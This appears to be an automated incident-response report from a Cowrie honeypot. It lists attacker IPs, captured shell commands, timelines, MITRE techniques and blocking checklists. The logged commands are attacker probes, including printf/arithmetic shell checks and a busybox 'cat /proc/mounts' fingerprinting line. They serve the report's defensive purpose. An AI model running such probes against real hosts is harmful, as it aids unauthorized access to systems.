| `2026-12-17 04:02:01` | `cowrie.login.success` |
| `2026-12-17 04:02:01` | `cowrie.session.params` |
| `2026-12-17 04:02:01` | `cowrie.command.input` |
| `2026-12-17 04:02:01` | `cowrie.command.failed` |
| `2026-12-17 04:02:01` | `cowrie.command.input` |
| `2026-12-17 04:02:01` | `cowrie.command.failed` |
| `2026-12-17 04:02:01` | `cowrie.command.input` |
| `2026-12-17 04:02:01` | `cowrie.log.closed` |
| `2026-12-17 04:02:01` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.204[.]95` to AbuseIPDB if not already reported
- [ ] Block `35.210.204[.]95` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a79c30048a51

| Field | Detail |
|---|---|
| **Source IP** | `86.38.187[.]26` |
| **First Seen** | 2026-12-17 04:20 |
| **Last Seen** | 2026-12-17 04:20 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (compatible; Infrawatch/1.0; +hxxps://infrawat.ch/), Accept: */*, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:20:51` | `cowrie.session.connect` |
| `2026-12-17 04:20:51` | `cowrie.login.success` |
| `2026-12-17 04:20:52` | `cowrie.session.params` |
| `2026-12-17 04:20:52` | `cowrie.command.input` |
| `2026-12-17 04:20:52` | `cowrie.command.input` |
| `2026-12-17 04:20:52` | `cowrie.command.failed` |
| `2026-12-17 04:20:52` | `cowrie.command.input` |
| `2026-12-17 04:20:52` | `cowrie.command.failed` |
| `2026-12-17 04:20:52` | `cowrie.command.input` |
| `2026-12-17 04:20:52` | `cowrie.log.closed` |
| `2026-12-17 04:20:52` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `86.38.187[.]26` to AbuseIPDB if not already reported
- [ ] Block `86.38.187[.]26` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-66b7b7e1dbe6

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:20 |
| **Last Seen** | 2026-12-17 04:21 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4938187a2d3b5ef1d785e5080cc8616d_small_control'"'"' '"'"'check_4938187a2d3b5ef1d785e5080cc8616d'"'"'', printf '\n%s|%s\n' 'check_4938187a2d3b5ef1d785e5080cc8616d_small_control' 'check_4938187a2d3b5ef1d785e5080cc8616d', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_4938187a2d3b5ef1d785e5080cc8616d_small_math'"'"' "$((799*321+24))"', (799*321+24, printf '\n%s|%s\n' 'check_4938187a2d3b5ef1d785e5080cc8616d_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:20:52` | `cowrie.session.connect` |
| `2026-12-17 04:20:52` | `cowrie.client.version` |
| `2026-12-17 04:20:52` | `cowrie.client.kex` |
| `2026-12-17 04:20:55` | `cowrie.login.success` |
| `2026-12-17 04:20:58` | `cowrie.client.size` |
| `2026-12-17 04:20:59` | `cowrie.session.params` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| `2026-12-17 04:21:00` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c436b4bdc2ca

| Field | Detail |
|---|---|
| **Source IP** | `94.183.6[.]186` |
| **First Seen** | 2026-12-17 04:21 |
| **Last Seen** | 2026-12-17 04:21 |
| **Session Duration** | 32s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `enable, system, shell, sh, cat /proc/mounts; /bin/busybox HVMJG` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1083 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:21:17` | `cowrie.session.connect` |
| `2026-12-17 04:21:18` | `cowrie.telnet.option` |
| `2026-12-17 04:21:18` | `cowrie.login.success` |
| `2026-12-17 04:21:19` | `cowrie.session.params` |
| `2026-12-17 04:21:19` | `cowrie.command.input` |
| `2026-12-17 04:21:19` | `cowrie.command.failed` |
| `2026-12-17 04:21:19` | `cowrie.command.input` |
| `2026-12-17 04:21:19` | `cowrie.command.failed` |
| `2026-12-17 04:21:19` | `cowrie.command.input` |
| `2026-12-17 04:21:19` | `cowrie.command.failed` |
| `2026-12-17 04:21:19` | `cowrie.command.input` |
| `2026-12-17 04:21:20` | `cowrie.command.input` |
| `2026-12-17 04:21:50` | `cowrie.log.closed` |
| `2026-12-17 04:21:50` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `94.183.6[.]186` to AbuseIPDB if not already reported
- [ ] Block `94.183.6[.]186` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1ab3cd969925

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:22 |
| **Last Seen** | 2026-12-17 04:22 |
| **Session Duration** | 8s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1780b5bd1d073673c334840e2614ee8a_small_control'"'"' '"'"'check_1780b5bd1d073673c334840e2614ee8a'"'"'', printf '\n%s|%s\n' 'check_1780b5bd1d073673c334840e2614ee8a_small_control' 'check_1780b5bd1d073673c334840e2614ee8a', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_1780b5bd1d073673c334840e2614ee8a_small_math'"'"' "$((35*940+3))"', (35*940+3, printf '\n%s|%s\n' 'check_1780b5bd1d073673c334840e2614ee8a_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:22:43` | `cowrie.session.connect` |
| `2026-12-17 04:22:44` | `cowrie.client.version` |
| `2026-12-17 04:22:44` | `cowrie.client.kex` |
| `2026-12-17 04:22:47` | `cowrie.login.success` |
| `2026-12-17 04:22:49` | `cowrie.client.size` |
| `2026-12-17 04:22:49` | `cowrie.session.params` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| `2026-12-17 04:22:50` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-49ad9638af46

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:24 |
| **Last Seen** | 2026-12-17 04:24 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_91735310be1ab7e7090bf5010df1f624_small_control'"'"' '"'"'check_91735310be1ab7e7090bf5010df1f624'"'"'', printf '\n%s|%s\n' 'check_91735310be1ab7e7090bf5010df1f624_small_control' 'check_91735310be1ab7e7090bf5010df1f624', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_91735310be1ab7e7090bf5010df1f624_small_math'"'"' "$((347*454+85))"', (347*454+85, printf '\n%s|%s\n' 'check_91735310be1ab7e7090bf5010df1f624_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:24:30` | `cowrie.session.connect` |
| `2026-12-17 04:24:31` | `cowrie.client.version` |
| `2026-12-17 04:24:31` | `cowrie.client.kex` |
| `2026-12-17 04:24:33` | `cowrie.login.success` |
| `2026-12-17 04:24:35` | `cowrie.client.size` |
| `2026-12-17 04:24:36` | `cowrie.session.params` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| `2026-12-17 04:24:37` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9578acfb6856

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:26 |
| **Last Seen** | 2026-12-17 04:26 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d10101de3bd0259a1b14810af0a6b8f0_small_control'"'"' '"'"'check_d10101de3bd0259a1b14810af0a6b8f0'"'"'', printf '\n%s|%s\n' 'check_d10101de3bd0259a1b14810af0a6b8f0_small_control' 'check_d10101de3bd0259a1b14810af0a6b8f0', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d10101de3bd0259a1b14810af0a6b8f0_small_math'"'"' "$((665*479+59))"', (665*479+59, printf '\n%s|%s\n' 'check_d10101de3bd0259a1b14810af0a6b8f0_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:26:21` | `cowrie.session.connect` |
| `2026-12-17 04:26:22` | `cowrie.client.version` |
| `2026-12-17 04:26:22` | `cowrie.client.kex` |
| `2026-12-17 04:26:25` | `cowrie.login.success` |
| `2026-12-17 04:26:27` | `cowrie.client.size` |
| `2026-12-17 04:26:28` | `cowrie.session.params` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| `2026-12-17 04:26:29` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-c2114de7dcc3

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:28 |
| **Last Seen** | 2026-12-17 04:28 |
| **Session Duration** | 9s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6139eba19c0a92f9169f5c0ff15da18a_small_control'"'"' '"'"'check_6139eba19c0a92f9169f5c0ff15da18a'"'"'', printf '\n%s|%s\n' 'check_6139eba19c0a92f9169f5c0ff15da18a_small_control' 'check_6139eba19c0a92f9169f5c0ff15da18a', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_6139eba19c0a92f9169f5c0ff15da18a_small_math'"'"' "$((962*862+58))"', (962*862+58, printf '\n%s|%s\n' 'check_6139eba19c0a92f9169f5c0ff15da18a_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:28:12` | `cowrie.session.connect` |
| `2026-12-17 04:28:12` | `cowrie.client.version` |
| `2026-12-17 04:28:12` | `cowrie.client.kex` |
| `2026-12-17 04:28:15` | `cowrie.login.success` |
| `2026-12-17 04:28:17` | `cowrie.client.size` |
| `2026-12-17 04:28:18` | `cowrie.session.params` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| `2026-12-17 04:28:19` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e5be6e13c857

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:31 |
| **Last Seen** | 2026-12-17 04:32 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_941c83b329d5217f5e93c310b82ee712_small_control'"'"' '"'"'check_941c83b329d5217f5e93c310b82ee712'"'"'', printf '\n%s|%s\n' 'check_941c83b329d5217f5e93c310b82ee712_small_control' 'check_941c83b329d5217f5e93c310b82ee712', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_941c83b329d5217f5e93c310b82ee712_small_math'"'"' "$((31*22+87))"', (31*22+87, printf '\n%s|%s\n' 'check_941c83b329d5217f5e93c310b82ee712_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:31:49` | `cowrie.session.connect` |
| `2026-12-17 04:31:50` | `cowrie.client.version` |
| `2026-12-17 04:31:50` | `cowrie.client.kex` |
| `2026-12-17 04:31:55` | `cowrie.login.success` |
| `2026-12-17 04:31:57` | `cowrie.client.size` |
| `2026-12-17 04:31:57` | `cowrie.session.params` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| `2026-12-17 04:31:58` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-951e2382c181

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:33 |
| **Last Seen** | 2026-12-17 04:33 |
| **Session Duration** | 10s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_baae9c542b020a9d97fe9544f98cd4bb_small_control'"'"' '"'"'check_baae9c542b020a9d97fe9544f98cd4bb'"'"'', printf '\n%s|%s\n' 'check_baae9c542b020a9d97fe9544f98cd4bb_small_control' 'check_baae9c542b020a9d97fe9544f98cd4bb', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_baae9c542b020a9d97fe9544f98cd4bb_small_math'"'"' "$((932*381+67))"', (932*381+67, printf '\n%s|%s\n' 'check_baae9c542b020a9d97fe9544f98cd4bb_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:33:39` | `cowrie.session.connect` |
| `2026-12-17 04:33:40` | `cowrie.client.version` |
| `2026-12-17 04:33:40` | `cowrie.client.kex` |
| `2026-12-17 04:33:44` | `cowrie.login.success` |
| `2026-12-17 04:33:46` | `cowrie.client.size` |
| `2026-12-17 04:33:47` | `cowrie.session.params` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| `2026-12-17 04:33:48` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f8d4752d9325

| Field | Detail |
|---|---|
| **Source IP** | `92.118.39[.]75` |
| **First Seen** | 2026-12-17 04:35 |
| **Last Seen** | 2026-12-17 04:35 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2646eed3467a1d6ab2639291f40fb890_small_control'"'"' '"'"'check_2646eed3467a1d6ab2639291f40fb890'"'"'', printf '\n%s|%s\n' 'check_2646eed3467a1d6ab2639291f40fb890_small_control' 'check_2646eed3467a1d6ab2639291f40fb890', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_2646eed3467a1d6ab2639291f40fb890_small_math'"'"' "$((826*689+2))"', (826*689+2, printf '\n%s|%s\n' 'check_2646eed3467a1d6ab2639291f40fb890_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:35:41` | `cowrie.session.connect` |
| `2026-12-17 04:35:42` | `cowrie.client.version` |
| `2026-12-17 04:35:42` | `cowrie.client.kex` |
| `2026-12-17 04:35:46` | `cowrie.login.success` |
| `2026-12-17 04:35:49` | `cowrie.client.size` |
| `2026-12-17 04:35:50` | `cowrie.session.params` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| `2026-12-17 04:35:51` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `92.118.39[.]75` to AbuseIPDB if not already reported
- [ ] Block `92.118.39[.]75` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (242) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-e1bcf854a268 | HIGH | `172.190.13[.]234` | 2026-12-17 04:36 | Y | 17 | 1 | `T1021.004 · T1078 · T1083` |
| IR-d4175e7be36c | HIGH | `92.118.39[.]75` | 2026-12-17 04:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-66ff7b9b4cc3 | HIGH | `92.118.39[.]75` | 2026-12-17 04:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aeaaf08cc83b | HIGH | `92.118.39[.]75` | 2026-12-17 04:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d7fc3377a090 | HIGH | `92.118.39[.]75` | 2026-12-17 04:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-13d49e644c2d | HIGH | `92.118.39[.]75` | 2026-12-17 04:46 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6363dbb30965 | HIGH | `92.118.39[.]75` | 2026-12-17 04:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-996361892f96 | HIGH | `14.103.120[.]124` | 2026-12-17 04:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-04472e400c3d | HIGH | `206.42.56[.]78` | 2026-12-17 04:51 | Y | 1 | 0 | `T1078 · T1592` |
| IR-1c36bcfb7c44 | HIGH | `183.56.197[.]63` | 2026-12-17 04:52 | Y | 2 | 0 | `T1021.004 · T1078 · T1592` |
| IR-75c6d5acad08 | HIGH | `2.57.122[.]150` | 2026-12-17 05:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1435701e00ba | HIGH | `2.57.122[.]150` | 2026-12-17 05:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9578bc55473d | HIGH | `2.57.122[.]150` | 2026-12-17 05:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-767d58b8714d | HIGH | `62.234.190[.]216` | 2026-12-17 05:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-af8d61758638 | HIGH | `2.57.122[.]150` | 2026-12-17 05:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-68c3c7218549 | HIGH | `2.57.122[.]150` | 2026-12-17 05:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-046a155c94f7 | HIGH | `2.57.122[.]150` | 2026-12-17 05:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a07535e0e686 | HIGH | `2.57.122[.]150` | 2026-12-17 05:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eec3a964e1f9 | HIGH | `2.57.122[.]150` | 2026-12-17 05:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-eb5f93d7effb | HIGH | `2.57.122[.]150` | 2026-12-17 05:13 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-690718c8be09 | HIGH | `2.57.122[.]150` | 2026-12-17 05:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dd4d7f3648ac | HIGH | `2.57.122[.]150` | 2026-12-17 05:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bc5cfbe2f0bc | HIGH | `2.57.122[.]150` | 2026-12-17 05:17 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d1f9d6e1b09f | HIGH | `2.57.122[.]150` | 2026-12-17 05:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-703dd38b1a51 | HIGH | `2.57.122[.]150` | 2026-12-17 05:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7a9401d29e3f | HIGH | `2.57.122[.]150` | 2026-12-17 05:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c30c2f2c40d1 | HIGH | `2.57.122[.]150` | 2026-12-17 05:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2acb02a9beb5 | HIGH | `2.57.122[.]150` | 2026-12-17 05:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9a7932b550c5 | HIGH | `2.57.122[.]150` | 2026-12-17 05:25 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5964cec3d554 | HIGH | `2.57.122[.]150` | 2026-12-17 05:26 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d156afeccb3a | HIGH | `2.57.122[.]150` | 2026-12-17 05:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8de7da790e36 | HIGH | `2.57.122[.]150` | 2026-12-17 05:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5e7a6e091465 | HIGH | `2.57.122[.]150` | 2026-12-17 05:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-46783b6a7c6b | HIGH | `2.57.122[.]150` | 2026-12-17 05:32 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-361296ddea3e | HIGH | `2.57.122[.]150` | 2026-12-17 05:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b2c2a71e3a5e | HIGH | `2.57.122[.]150` | 2026-12-17 05:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7541eca5132c | HIGH | `2.57.122[.]150` | 2026-12-17 05:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-165cb0b91a75 | HIGH | `2.57.122[.]150` | 2026-12-17 05:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2f7189718442 | HIGH | `2.57.122[.]150` | 2026-12-17 05:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0533366fb60c | HIGH | `2.57.122[.]150` | 2026-12-17 05:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ac6a7022432c | HIGH | `2.57.122[.]150` | 2026-12-17 05:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-a5d486ce97ee | HIGH | `2.57.122[.]150` | 2026-12-17 05:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d72efe9b94b9 | HIGH | `2.57.122[.]150` | 2026-12-17 05:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f8772ae3af69 | HIGH | `2.57.122[.]150` | 2026-12-17 05:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-45043d97f20b | HIGH | `2.57.122[.]150` | 2026-12-17 05:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ab2c96abe985 | HIGH | `2.57.122[.]150` | 2026-12-17 05:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5b69f094a6af | HIGH | `2.57.122[.]150` | 2026-12-17 05:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1676cb2c370e | HIGH | `2.57.122[.]150` | 2026-12-17 05:49 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-596f79cf7274 | HIGH | `2.57.122[.]150` | 2026-12-17 05:51 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e91daec4e499 | HIGH | `2.57.122[.]150` | 2026-12-17 05:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8d0bf3abde5d | HIGH | `2.57.122[.]150` | 2026-12-17 05:53 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9fff4d0ae703 | HIGH | `2.57.122[.]150` | 2026-12-17 05:54 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1d870afb0721 | HIGH | `2.57.122[.]150` | 2026-12-17 05:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9c5b68de8d3a | HIGH | `2.57.122[.]150` | 2026-12-17 05:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0276f05aba34 | HIGH | `2.57.122[.]150` | 2026-12-17 05:58 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f17a6f4087d9 | HIGH | `2.57.122[.]150` | 2026-12-17 05:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e94e86586dad | HIGH | `2.57.122[.]150` | 2026-12-17 06:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-590f21499b97 | HIGH | `2.57.122[.]150` | 2026-12-17 06:02 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-512f77960afd | HIGH | `2.57.122[.]150` | 2026-12-17 06:03 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
